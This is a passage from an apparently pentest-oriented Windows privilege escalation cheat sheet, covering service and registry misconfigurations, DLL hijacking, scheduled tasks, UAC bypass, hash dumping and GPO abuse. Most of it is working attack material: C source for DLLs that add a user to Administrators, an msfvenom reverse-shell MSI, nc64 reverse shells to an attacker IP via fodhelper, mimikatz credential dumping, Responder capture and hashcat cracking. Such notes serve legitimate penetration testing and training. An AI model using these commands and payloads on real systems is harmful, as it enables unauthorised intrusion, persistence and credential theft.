    P["C:\Program Files\My App\Service Folder\svc.exe<br/>(no quotes)"] --> T1["1. C:\Program.exe"]
    T1 --> T2["2. C:\Program Files\My.exe"]
    T2 --> T3["3. C:\Program Files\My App\Service.exe"]
    T3 --> T4["4. C:\Program Files\My App\Service Folder\svc.exe ✅"]
```

📌 **Explanation:** If the binary path contains **spaces** and is not wrapped in **quotes**, Windows cannot tell whether a space is part of the folder name or separates the program from its arguments, so it tries every possibility in the order shown in the diagram. If you can write to any of those folders (for example `C:\Program Files\My App\`) → you place `Service.exe` there, and it runs as SYSTEM before the real program.

```powershell
# find unquoted paths
Get-CimInstance win32_service | ?{ $_.PathName -notmatch '^"' -and $_.PathName -match ' ' -and $_.PathName -notmatch '^C:\\Windows\\' } | select Name,StartMode,StartName,PathName
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """

# check that you can write to the folder
icacls "C:\Program Files\My App"
```

```powershell
copy C:\Users\Public\evil.exe "C:\Program Files\My App\Service.exe"
sc.exe stop <SERVICE>; sc.exe start <SERVICE>
```

## 7.4 Weak Service Registry Permissions

```powershell
Get-Acl HKLM:\SYSTEM\CurrentControlSet\Services\<SERVICE> | Format-List
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\<SERVICE>" -Name ImagePath -Value "C:\Users\Public\evil.exe"
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\<SERVICE>"
```

📌 **Explanation:** Each service's settings are stored in `HKLM\SYSTEM\CurrentControlSet\Services\<name>`. If you cannot change the service with `sc` but its registry key is writable (`FullControl` or `SetValue` for Users), change `ImagePath` directly: the same result as `sc config binPath`.

## 7.5 Registry AppendData / CreateSubKey (Perfusion)

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FPerfusion-181717?logo=github)](https://github.com/itm4n/Perfusion)

```powershell
.\Perfusion.exe -c cmd -i
```

📌 **Explanation:** Even if you cannot change the values of the service key, if you can **create a new subkey** inside it (CreateSubKey / AppendData), as with the `RpcEptMapper` and `Dnscache` services on **Windows 7 / Server 2008 R2**, you can create a key named `Performance` and specify a DLL in it. When anyone requests performance counters (WMI), your DLL is loaded into a process running as SYSTEM. Perfusion does this automatically.

## 7.6 Recovery Actions

```powershell
sc.exe qfailure <SERVICE>
```

📌 **Explanation:** Services can have a command that runs **when they crash** (Run a program). If the specified program is writable, or you can change the recovery action, and you can crash the service → your code runs with its privileges.

## 7.7 A disabled service

```powershell
sc.exe config <SERVICE> start= demand      # if you have the right to change settings
sc.exe config <SERVICE> depend= ""         # if it depends on a disabled service
```

📌 **Explanation:** Sometimes you find a weak service that is `START_TYPE = DISABLED`. If you have `DC` (change config), you can set it to `demand` (manual) and start it.

## Managing services

```powershell
sc.exe create SimpleService binPath= "C:\Users\Public\simpleService.exe"   # create (needs admin)
sc.exe delete SimpleService                                                # delete
Restart-Service -Name SimpleService
```

## DLLs loaded by a service

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20ListDLLs-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/listdlls)

```powershell
.\Listdlls64.exe /accepteula simpleService
```

📌 **Explanation:** It shows the DLLs the process has loaded, which is useful for finding a DLL loaded from a folder you can write to (section 9).

---

# 8️⃣ Programs & Processes

![Programs and processes](../images/diag-lpe-programs.png)
*Look for: **installed programs** with a version that has a CVE or writable folders → **processes running as SYSTEM** whose files are writable → **ports on 127.0.0.1** (internal admin panels) → **command lines** containing passwords.*

```powershell
Get-Process
Get-CimInstance win32_process | select ProcessId,Name,ExecutablePath,CommandLine
tasklist /v
tasklist /svc                                            # every process and the services inside it
wmic process list full | Select-String 'executablepath=C:' | Select-String -NotMatch 'system32|syswow'

# installed programs
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select DisplayName,DisplayVersion        # 64-bit
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select DisplayName,DisplayVersion   # 32-bit
Get-ChildItem "C:\Program Files", "C:\Program Files (x86)"
```

📌 **Explanation:** Look for:
- **Third-party** programs running from folders other than `System32` (their permissions are often weak).
- **Old versions** of programs with a known CVE (search by DisplayVersion).
- `CommandLine` sometimes contains passwords passed as arguments.

## Writable program folders

```powershell
.\accesschk.exe /accepteula -uwdqs Users "C:\Program Files"
.\accesschk.exe /accepteula -uwdqs "Authenticated Users" "C:\Program Files (x86)"
Get-ChildItem "C:\Program Files","C:\Program Files (x86)" -Directory | %{ $a = icacls $_.FullName; if ($a -match "(Everyone|Users|Authenticated Users):\(.*(F|M|W)") { $_.FullName } }
```

📌 **Explanation:** If the folder of a program that runs as SYSTEM (a service) or that an admin runs is writable, you can replace the exe or place a DLL next to it (DLL Hijacking – section 9).

## GUI programs running as SYSTEM (Insecure GUI Apps)

```powershell
tasklist /v /fi "username eq system" | findstr /v /i "svchost csrss winlogon services lsass smss"
```

📌 **Explanation:** If a program with a GUI runs as SYSTEM and you can interact with it (RDP / console), look for any **File → Open / Save As** window: type `C:\Windows\System32\cmd.exe` in the address bar and press Enter (or right-click → Open) → cmd opens as SYSTEM because it is a child of that process.

## Drivers

```powershell
driverquery /v /fo list
Get-CimInstance Win32_PnPSignedDriver | select DeviceName,DriverVersion,Manufacturer | ?{ $_.Manufacturer -notmatch 'Microsoft' }
```

📌 **Explanation:** Third-party drivers may have known vulnerabilities (CVEs) that give you kernel code execution. Search for the driver's name and version.

## Windows Subsystem for Linux (WSL)

```powershell
wsl --list --verbose
wsl whoami
wsl -u root id
C:\Windows\System32\bash.exe
dir \\wsl$\
```

📌 **Explanation:** If WSL is installed, its default user is sometimes **root**, or you can enter with `-u root` without a password. From there you can open ports (bind shell) or read the distro's files (`\\wsl$\`), which may contain SSH keys and history.

> 🧪 **Worked example:** `netstat -ano | findstr LISTENING` → `127.0.0.1:8080` belongs to a process running as SYSTEM (the admin panel of a backup program) → port forward (`ssh -L 8080:127.0.0.1:8080` or chisel) → the default password works → it has a "run script before backup" option → a command as SYSTEM.

---

# 9️⃣ DLL Hijacking

## The idea

When a program loads a DLL **without a full path** (for example `LoadLibrary("helper.dll")`), Windows searches for it in folders in a specific order. If you can put a DLL with the same name in a folder that is **searched before** the real DLL's location (or the DLL does not exist at all), the program loads your DLL and your code runs **with the program's privileges**.

## Search order (SafeDllSearchMode enabled – the default)

```mermaid
flowchart TD
    A["1. The program's own folder (Application Directory)"] --> B["2. System Directory – C:\Windows\System32"]
    B --> C["3. 16-bit System Directory – C:\Windows\System"]
    C --> D["4. Windows Directory – C:\Windows"]
    D --> E["5. Current Working Directory"]
    E --> F["6. PATH folders in order"]
```

![DLL search order and Phantom DLL](../images/diag-lpe-dll-order.png)
*If the program loads a DLL without a full path and it is not a KnownDLL: the program folder → System32 → System → Windows → the current folder → **%PATH%**. Any **writable** folder before the real DLL's location (or a DLL that does not exist at all = **Phantom**) = hijack. Procmon: `NAME NOT FOUND`.*

📌 **Explanation:** Before this order, Windows checks **KnownDLLs** (`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`). Those DLLs are always loaded from System32 and cannot be hijacked.

🎯 **Practical scenarios:**
1. **The program folder is writable:** the program is in `C:\VulnApp\` and you can write there → put the DLL next to the exe (priority number 1).
2. **The DLL does not exist (Phantom DLL):** the program looks for a DLL that is not anywhere → the search reaches the PATH. If a PATH folder is writable (such as `C:\Python27\`) → put it there.
3. **A writable folder inside System32** (for example after SeManageVolume).

## How do you find a missing DLL? (Process Monitor)

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20Process%20Monitor-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)

📌 **Steps:** run Procmon (on a test machine with the same program, because it needs admin) and set these filters:
- `Process Name` **is** `vulnapp.exe`
- `Result` **is** `NAME NOT FOUND`
- `Path` **ends with** `.dll`

Each line = a place where the program looked for a DLL and did not find it. If you can write to that place on the target machine → a vulnerability.

```powershell
# does the PATH contain writable folders?
$env:Path -split ';' | %{ if ($_ -and (Test-Path $_)) { icacls $_ | Select-String "Users|Everyone|Authenticated" } }
```

## Writing the DLL

```c
// malicious-lib.c – if you know the name of the function the program calls
#include <windows.h>
#include <stdlib.h>

__declspec(dllexport) int add_numbers(int a, int b) {
    system("cmd /c net localgroup administrators <USER> /add");
    return a + b;
}
```

```c
// if you do not know the exports – DllMain runs as soon as the DLL is loaded
#include <windows.h>
#include <stdlib.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        system("cmd /c net localgroup administrators <USER> /add");
    }
    return TRUE;
}
```

```bash
x86_64-w64-mingw32-gcc -shared -o malicious-lib.dll malicious-lib.c
```

📌 **Explanation:**
- The first way: you export the same function name, so the program works normally after running your code.
- The second way (`DllMain`): works with any program, but the program may crash if it cannot find the functions it needs, so it is more obvious and less stealthy. The `DLL_PROCESS_ATTACH` condition keeps the code from running several times.
- The architecture must match the program (x64 → `x86_64-w64-mingw32`, x86 → `i686-w64-mingw32`).

> 🧪 **Worked example:** the `VendorUpdater` service (SYSTEM, and the user can restart it) → Procmon: it looks for `version.dll` in `C:\Program Files\Vendor\` → `NAME NOT FOUND` → `icacls "C:\Program Files\Vendor"` → `BUILTIN\Users:(W)` → a DLL that adds your user to Administrators in `DllMain` → `sc stop VendorUpdater` and `sc start VendorUpdater` → local admin.

---

# 🔟 Registry Abuse

> ⚠️ **Important note:** most keys under `HKLM` need admin to write to. So these techniques are **privesc** only if the key's ACL is weak (check with `Get-Acl` or `accesschk -kw`); otherwise they are **persistence** after you become admin.

## 10.1 AlwaysInstallElevated

```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

📌 **Explanation:** A policy that lets any **MSI** file install with **SYSTEM** privileges even if an ordinary user started it. **Both values must be 1** (HKLM and HKCU), otherwise it will not work.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f msi -o evil.msi
```

```powershell
msiexec /quiet /qn /i C:\Users\Public\evil.msi
```

📌 **Explanation:** You create an MSI containing a payload and install it. `/quiet /qn` means no interface at all. An alternative without msfvenom: `Write-UserAddMSI` from PowerUp (it creates an MSI that adds an admin user).

## 10.2 Service ImagePath

📌 Explained in **7.4 Weak Service Registry Permissions**.

## 10.3 AppInit_DLLs

```powershell
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" -Name LoadAppInit_DLLs,AppInit_DLLs,RequireSignedAppInit_DLLs
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" -Name "LoadAppInit_DLLs" -Value 1
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" -Name "AppInit_DLLs" -Value "C:\Path\To\Library1.dll;C:\Path\To\Library2.dll"
```

📌 **Explanation:** The DLLs in `AppInit_DLLs` are loaded into **every process that loads `user32.dll`** (almost every program with an interface). `LoadAppInit_DLLs=1` turns the feature on. ⚠️ Since Windows 8 the feature **is disabled automatically if Secure Boot is on**, and `RequireSignedAppInit_DLLs=1` requires signed DLLs.

## 10.4 Run / RunOnce

```powershell
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"
Get-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Updater" -Value "C:\Users\Public\evil.exe"
```

📌 **Explanation:** The programs here run as soon as any user logs in, **with that user's privileges**. 🎯 The privesc: if **the exe** listed in `HKLM\...\Run` is writable (`icacls`), replace it and wait for an admin to log in → your code runs with their privileges.

## 10.4.1 Startup Folder

```powershell
icacls "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"          # All users
dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
dir "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"               # Current user
copy C:\Users\Public\evil.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\"
```

📌 **Explanation:** Any file (exe / bat / lnk) in the **StartUp** folder runs when the user logs in. The `ProgramData\...\StartUp` folder applies to **all users**: if it is writable (`BUILTIN\Users:(W)` or `(F)`), put a payload there and wait for an admin to log in.

## 10.4.2 Autoruns (every automatic start location)

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20Autoruns-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns)

```powershell
.\autorunsc64.exe -accepteula -a * -c -h -s > autoruns.csv
Get-CimInstance Win32_StartupCommand | select Name,Command,Location,User
```

📌 **Explanation:** **Autoruns** gathers everything that starts automatically (Run keys, Startup, services, tasks, drivers, Winlogon, AppInit, COM ...) in one place. Check every `Command` to see whether its file is writable.

## 10.4.3 COM Hijacking / COM DLL Overwriting

```powershell
# are COM objects loaded from a writable DLL?
Get-ChildItem "HKLM:\SOFTWARE\Classes\CLSID" -ErrorAction SilentlyContinue | %{ (Get-ItemProperty "$($_.PSPath)\InprocServer32" -ErrorAction SilentlyContinue).'(default)' } | ?{ $_ -and $_ -notmatch 'System32|SysWOW64' } | sort -Unique
```

📌 **Explanation:** COM objects are identified by a CLSID, and their DLL is set in `InprocServer32`. Two ways:
- **COM DLL Overwriting:** if the DLL itself is writable and a privileged process uses it → replace it.
- **COM Hijacking:** Windows looks in `HKCU\Software\Classes\CLSID` **before** `HKLM`. If a privileged process (running in your user's session) loads a specific CLSID, you create a copy in HKCU that points to your DLL. (Usually persistence or a UAC bypass more than privesc.) Use **Procmon** with the filters `Result = NAME NOT FOUND` and `Path contains InprocServer32` to find CLSIDs that are looked up in HKCU and do not exist.

## 10.5 Winlogon (Shell / Userinit)

```powershell
Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | select Shell,Userinit
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name "Shell" -Value "explorer.exe, C:\Users\Public\evil.exe"
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name "Shell" -Value "explorer.exe"     # restore it
```

📌 **Explanation:** `Shell` is the program that runs as the interface after login (the default is `explorer.exe`), and `Userinit` runs before it. If you put your program after `explorer.exe` separated by a comma, both run at every login. If you change it to `cmd.exe` only, the user gets cmd instead of the desktop (very obvious).

## 10.6 Registry hives (for reference)

| Key | File on disk |
|---|---|
| `HKLM\SAM` | `C:\Windows\System32\config\SAM` |
| `HKLM\SECURITY` | `C:\Windows\System32\config\SECURITY` |
| `HKLM\SOFTWARE` | `C:\Windows\System32\config\SOFTWARE` |
| `HKLM\SYSTEM` | `C:\Windows\System32\config\SYSTEM` |
| `HKU\.DEFAULT` | `C:\Windows\System32\config\DEFAULT` |
| `HKCU` | `C:\Users\<User>\NTUSER.DAT` |
| `HKCU\Software\Classes` | `C:\Users\<User>\AppData\Local\Microsoft\Windows\UsrClass.dat` |
| `HKCR` | Not a file: a merge of `HKLM\SOFTWARE\Classes` + `HKCU\Software\Classes` |
| `HKCC` | Not a file: a link to `HKLM\SYSTEM\CurrentControlSet\Hardware Profiles\Current` |

📌 **Explanation:** These files are locked while Windows is running, which is why you use `reg save` or Shadow Copies to copy them.

> 🧪 **Worked example:** `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` = 1 and **the same value in HKCU** → an MSI that adds your user to Administrators → `msiexec /quiet /qn /i C:\Temp\add.msi` → it installed as SYSTEM → local admin. If only one key = 1, the attack **will not work**.

---

# 1️⃣1️⃣ Scheduled Tasks

![Scheduled task abuse](../images/diag-lpe-schtask.png)
*The task runs as **SYSTEM**, but the file it runs is **writable**: (1) `schtasks /query /v` → (2) `icacls` → `Users:(M)` → (3) add your command → (4-5) at the first trigger → your command ran as SYSTEM.*

```powershell
Get-ScheduledTask | ?{ $_.TaskPath -notlike "\Microsoft*" } | select TaskName,TaskPath,State
schtasks /query /fo LIST /v
Get-ScheduledTask -TaskName "MyTask" | Get-ScheduledTaskInfo           # the last and next run
Get-ScheduledTask -TaskName "MyTask" | Format-List *
(Get-ScheduledTask -TaskName "MyTask").Actions                          # the program and its arguments
(Get-ScheduledTask -TaskName "MyTask").Principal                        # which user it runs as
Get-ScheduledTask | ForEach-Object { [pscustomobject]@{Name=$_.TaskName; User=$_.Principal.UserId; Exec=$_.Actions.Execute; Args=$_.Actions.Arguments} }
Export-ScheduledTask -TaskName "MyTask" -TaskPath "\"
```

📌 **Explanation:** Look for tasks that:
1. Run as **SYSTEM** or an admin (`Principal.UserId`).
2. Run **a writable file** (`icacls` on `Actions.Execute`) or a script in a writable folder.
3. Repeat (every minute / hour) so you do not wait long.

The `-notlike "\Microsoft*"` filter removes the original Windows tasks (hundreds) so you can focus on the ones created by hand.

```powershell
icacls "C:\Scripts\backup.ps1"
Add-Content "C:\Scripts\backup.ps1" "`nnet localgroup administrators <USER> /add"
```

📌 **Explanation:** If the script is writable, add your line and wait for the task to run.

> 🧪 **Worked example:** a task called `DailyCleanup` running as SYSTEM executes `C:\Scripts\cleanup.ps1` every hour → `icacls C:\Scripts\cleanup.ps1` → `BUILTIN\Users:(M)` → `Add-Content C:\Scripts\cleanup.ps1 'net localgroup administrators corp\student1 /add'` → an hour later you are admin → **put the script back as it was**.

---

# 1️⃣2️⃣ UAC Bypass

## The idea

**UAC** makes even an admin run with a **Medium Integrity** token (ordinary rights), and shows a prompt when higher rights are needed. A UAC bypass means you are **already an admin** but want to reach **High Integrity** without the prompt appearing. (Microsoft does not consider UAC a security boundary.)

![UAC bypass with fodhelper](../images/diag-lpe-uac.png)
*(1) your command in `HKCU\Software\Classes\ms-settings\Shell\Open\command` → (2) `fodhelper.exe` auto-elevates without a prompt → (3) it reads the handler from HKCU first → (4) your command ran at **High integrity**. For admins only, and it does not work with "Always notify".*

```powershell
whoami /groups | findstr /i "Label"           # Medium Mandatory Level = you need a bypass
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
```

📌 **Explanation:** `EnableLUA = 1` means UAC is on, `0` means off. `ConsentPromptBehaviorAdmin` sets the prompt level for admins:

| Value | Behavior |
|---|---|
| `0` | Elevates without any prompt |
| `1` | Asks for credentials on the Secure Desktop |
| `2` | Asks for consent on the Secure Desktop (Always Notify) |
| `3` | Asks for credentials on the normal desktop |
| `4` | Asks for consent on the normal desktop |
| `5` | Asks for consent only for non-Windows programs **(the default)** |

## Level 0 – no prompt

```powershell
Start-Process -FilePath "powershell.exe" -Verb RunAs
Start-Process -FilePath "C:\Users\Public\nc64.exe" -ArgumentList "<IP> <PORT> -e cmd.exe" -Verb RunAs -WindowStyle Hidden
```

📌 **Explanation:** `-Verb RunAs` = "Run as administrator", and since there is no prompt, it elevates immediately.

## Level 5 (the default) – fodhelper

[![GitHub](https://img.shields.io/badge/GitHub-hfiref0x%2FUACME-181717?logo=github)](https://github.com/hfiref0x/UACME)

```powershell
New-Item -Path 'HKCU:\Software\Classes\ms-settings\shell\open\command' -Force
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\shell\open\command' -Name 'DelegateExecute' -Value '' -Type String
Set-ItemProperty -Path 'HKCU:\Software\Classes\ms-settings\shell\open\command' -Name '(Default)' -Value 'C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe' -Type String
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

# cleanup
Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force
```

📌 **Explanation:** `fodhelper.exe` is a signed Windows program with **auto-elevate** (at level 5 it rises to High without a prompt). When it runs, it opens `ms-settings:`, and Windows looks for that protocol's handler in **HKCU first** (which you can write to without admin) before HKCR. So you put your command there and run fodhelper, and your command runs at **High Integrity**. ⚠️ Defender now detects this key. The **UACME** project has dozens of other techniques. It does not work at levels 1 and 2.

## Levels 1-4

📌 **Explanation:** The auto-elevate bypasses do not work. You need another route, such as **AlwaysInstallElevated** (10.1) if enabled, or exploiting a service / task that runs as SYSTEM.

> 🧪 **Worked example:** a shell as `corp\helpdesk` (a member of local Administrators), but `whoami /groups` says **Medium Mandatory Level** → `reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /ve /d "cmd.exe /c <command>" /f` and `reg add ... /v DelegateExecute /f` → `fodhelper.exe` → the command ran at **High** → `reg delete HKCU\Software\Classes\ms-settings /f`.

---

# 1️⃣3️⃣ Windows Hashes

## Hash types

| Type | Where | Can it be used for Pass-the-Hash? | hashcat mode |
|---|---|---|---|
| **LM** | SAM (old, disabled by default) | ✅ | `3000` |
| **NTLM (NT)** | SAM / NTDS.dit / LSASS | ✅ | `1000` |
| **Net-NTLMv1** | On the network (challenge-response) | ❌ (relay only) | `5500` |
| **Net-NTLMv2** | On the network (challenge-response) | ❌ (relay only) | `5600` |

![Local hashes – SAM and SYSTEM](../images/diag-lpe-sam.png)
*Needs admin / SYSTEM, SeBackup or a shadow copy: `reg save` for SAM and SYSTEM (the bootkey) → secretsdump, or `lsadump::sam` in memory → the local admin's NT hash → PtH (remotely for RID 500 only, or if `LocalAccountTokenFilterPolicy = 1`).*

```powershell
reg query HKLM\System\CurrentControlSet\Control\Lsa /v NoLMHash                  # 1 = LM hashes are not stored
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LMCompatibilityLevel      # missing / 3+ = NTLMv2 only
```

📌 **Explanation:** `NoLMHash=1` (the default since Vista) means LM is not stored. `LMCompatibilityLevel`: if it is below 3, the machine may send **Net-NTLMv1** (much easier to crack).

## How they are calculated

```text
LM:
 1. convert the password to uppercase
 2. pad it to 14 characters with NULLs
 3. split it into two halves of 7 characters
 4. make a DES key from each half
 5. encrypt the text "KGS!@#$%" with each key
 6. join the two results = LM hash

NTLM:
 MD4(UTF-16-LE(password))

Net-NTLMv1:
 C = server challenge (8 bytes)
 K1 | K2 | K3 = NT-hash + 5 zero bytes
 response = DES(K1,C) | DES(K2,C) | DES(K3,C)

Net-NTLMv2:
 SC = server challenge, CC = client challenge
 CC* = (X, time, CC2, domain name)
 v2-Hash = HMAC-MD5(NT-Hash, username, domain)
 LMv2 = HMAC-MD5(v2-Hash, SC, CC)
 NTv2 = HMAC-MD5(v2-Hash, SC, CC*)
 response = LMv2 | CC | NTv2 | CC*
```

📌 **Explanation:** **LM** is very weak: uppercase only, and split into two 7-character halves that can be cracked separately. **NTLM** is just MD4 without a salt → the same password = the same hash on any machine. **Net-NTLM** is not a stored hash; it is a response to a challenge sent over the network. You cannot Pass-the-Hash with it, but you may be able to crack or relay it.

## Dumping hashes

```text
mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # lsadump::sam                   # local users' hashes from SAM
mimikatz # sekurlsa::logonpasswords       # credentials of logged-in users (from LSASS memory)
mimikatz # lsadump::secrets               # LSA secrets (service passwords, the machine account ...)
```

📌 **Explanation:** `lsadump::sam` reads **SAM** (local users). `sekurlsa::logonpasswords` reads **LSASS** memory (users logged in now, including domain users). `token::elevate` lets you impersonate SYSTEM so you can read SAM.

## Stealing Net-NTLM with Responder

[![GitHub](https://img.shields.io/badge/GitHub-lgandx%2FResponder-181717?logo=github)](https://github.com/lgandx/Responder)

```bash
sudo python3 Responder.py -I <INTERFACE>
```

```powershell
# on the victim – any access to a share on your machine
dir \\<ATTACKER_IP>\test
```

📌 **Explanation:** Responder runs a fake SMB server. Any machine that tries to reach a share on yours automatically sends the user's Net-NTLMv2, and Responder displays it. It also poisons LLMNR / NBT-NS (when someone mistypes a machine name on the network).

## Cracking

```bash
curl -L https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz -o rockyou.txt.tar.gz
tar -xvf rockyou.txt.tar.gz

hashcat -m 3000 hash.txt rockyou.txt      # LM
hashcat -m 1000 hash.txt rockyou.txt      # NTLM
hashcat -m 5500 hash.txt rockyou.txt      # Net-NTLMv1
hashcat -m 5600 hash.txt rockyou.txt      # Net-NTLMv2

john --format=lm        --wordlist=rockyou.txt hash.txt
john --format=nt        --wordlist=rockyou.txt hash.txt
john --format=netntlm   --wordlist=rockyou.txt hash.txt
john --format=netntlmv2 --wordlist=rockyou.txt hash.txt
```

📌 **Explanation:** `-m` is the hash type. Without `-a`, hashcat uses a wordlist (`-a 0`). (The original notes had `-a 3` = brute-force with a mask, which does not use the wordlist.)

> 🧪 **Worked example:** admin on `WS01` → `reg save HKLM\SAM sam` and `reg save HKLM\SYSTEM system` → `secretsdump.py -sam sam -system system LOCAL` → the NT hash of **Administrator (RID 500)** → `nxc smb 10.0.10.0/24 -u Administrator -H <hash> --local-auth` → the same password on 12 machines (`Pwn3d!`) → exactly what **LAPS** prevents.

---

# 1️⃣4️⃣ Leaked Handles

[![GitHub](https://img.shields.io/badge/GitHub-lab52io%2FLeakedHandlesFinder-181717?logo=github)](https://github.com/lab52io/LeakedHandlesFinder)

## The idea

- **Handle** = a per-process reference to a kernel object (process, thread, token, file). Every process has its own **handle table**, and handles are the main gateway from user mode to privileged objects in the kernel.
- **Handle Inheritance:** when a process creates a child process with `bInheritHandles = TRUE`, every handle marked inheritable **is copied** into the child's table, **without another permission check**.
- **Handle Leakage:** if a process running as **SYSTEM** opens a handle to a privileged process / token (with a powerful access mask such as `PROCESS_ALL_ACCESS`) and then creates a **less** privileged child process that inherits its handles → the child (which you control) holds a handle to a SYSTEM object with the same access.

```mermaid
flowchart LR
    S["Process as SYSTEM<br/>holding a handle to a privileged process<br/>(PROCESS_ALL_ACCESS)"] -- "CreateProcess<br/>bInheritHandles=TRUE" --> L["Child process<br/>Low-priv (under your control)"]
    L -- "uses the inherited handle" --> X["Inject / Duplicate Token<br/>→ SYSTEM shell"]
```

```powershell
.\LeakedHandlesFinder.exe
```

📌 **Explanation:** It enumerates every leaked handle on the system (a low-priv process holding a handle to a high-priv process / thread / token) and can exploit them automatically to start a process with high privileges. The common scenario: third-party programs (updaters, services) start a UI or helper as an ordinary user, and it inherits their handles.

---

# 1️⃣5️⃣ Missing Patches & Kernel Exploits

![From build number to exploit](../images/diag-lpe-kernel.png)
*`systeminfo` / `Get-HotFix` → WES-NG / Watson → filter on "Elevation of Privilege" → **try it in a lab with the same build first** → a kernel exploit can crash the machine, so it is the last resort.*

## WES-NG

[![GitHub](https://img.shields.io/badge/GitHub-bitsadmin%2Fwesng-181717?logo=github)](https://github.com/bitsadmin/wesng)

```powershell
systeminfo > sysinfo.txt        # on the victim
```

```bash
python3 wes.py --update
python3 wes.py sysinfo.txt -i "Elevation of Privilege" --exploits-only
```

📌 **Explanation:** It takes the output of `systeminfo`, compares it with Microsoft's database, and lists the CVEs the machine is not patched for. `-i "Elevation of Privilege"` filters for privesc only, and `--exploits-only` for those with a public exploit. ⚠️ Kernel exploits can crash the machine: last resort.

## HiveNightmare / SeriousSAM (CVE-2021-36934)

[![GitHub](https://img.shields.io/badge/GitHub-GossiTheDog%2FHiveNightmare-181717?logo=github)](https://github.com/GossiTheDog/HiveNightmare)

```powershell
icacls C:\Windows\System32\config\SAM
# if you see:  BUILTIN\Users:(I)(RX)  → the machine is vulnerable
vssadmin list shadows            # there must be a shadow copy
.\HiveNightmare.exe
```

📌 **Explanation:** In some versions of Windows 10 / 11, the SAM, SYSTEM and SECURITY files were readable by any user. The files themselves are locked, but if a **Shadow Copy** exists you can read them from it (`\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM`). Then `secretsdump`, as with SeBackup.

> 🧪 **Worked example:** `systeminfo > sysinfo.txt` on the server → on your machine: `wes.py sysinfo.txt -i "Elevation of Privilege" --exploits-only` → a CVE in a component that was not updated → we tried the exploit on a VM with the same build → it worked → we used it on the target **as a last resort** after finding no misconfiguration.

---

# 1️⃣6️⃣ GPO Abuse (Local Admin through a GPO)

[![GitHub](https://img.shields.io/badge/GitHub-FSecureLABS%2FSharpGPOAbuse-181717?logo=github)](https://github.com/FSecureLABS/SharpGPOAbuse)
[![GitHub](https://img.shields.io/badge/GitHub-synacktiv%2FGPOddity-181717?logo=github)](https://github.com/synacktiv/GPOddity)

![GPO abuse → local admin](../images/diag-lpe-gpo-local.png)
*(1) Write on a GPO linked to the machine → SharpGPOAbuse (`--AddLocalAdmin` or an immediate task) → (2-3) at the next refresh (about 90 minutes, or `gpupdate /force`) the Group Policy client applies it as SYSTEM → (4) you are local admin.*

```powershell
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <USER> --GPOName "<Vulnerable GPO>"
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c net localgroup administrators <USER> /add" --GPOName "<Vulnerable GPO>"
gpupdate /force
```

📌 **Explanation:** If you have modify rights on a **GPO** applied to the machine (from the ACL enumeration in the AD note), you can add yourself as Local Admin or create a scheduled task that runs as SYSTEM on every machine the GPO applies to. `gpupdate /force` applies the change immediately instead of waiting (~90 minutes).

